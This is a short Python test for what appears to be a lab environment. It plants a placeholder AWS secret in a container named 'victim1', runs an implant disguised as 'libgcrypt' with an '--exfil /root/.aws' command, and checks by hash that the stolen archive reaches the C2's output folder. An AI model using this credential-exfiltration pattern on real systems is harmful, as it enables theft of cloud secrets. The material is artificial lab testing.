import glob, hashlib, os, subprocess

def test_tar_reaches_c2():
    subprocess.run(["docker", "compose", "exec", "-T", "victim1", "sh", "-c",
                    "mkdir -p /root/.aws && echo 'aws_secret_access_key=LABSECRET' > /root/.aws/credentials"],
                   check=True, cwd="/lab")
    out = subprocess.run(["docker", "compose", "exec", "-T", "victim1", "sh", "-c",
                          "~/.local/lib/libgcrypt --exfil /root/.aws"], capture_output=True,
                         text=True, check=True, cwd="/lab").stdout.strip()
    files = sorted(glob.glob("/out/exfil-*.tgz"))
    assert files and hashlib.sha256(open(files[-1], "rb").read()).hexdigest() == out
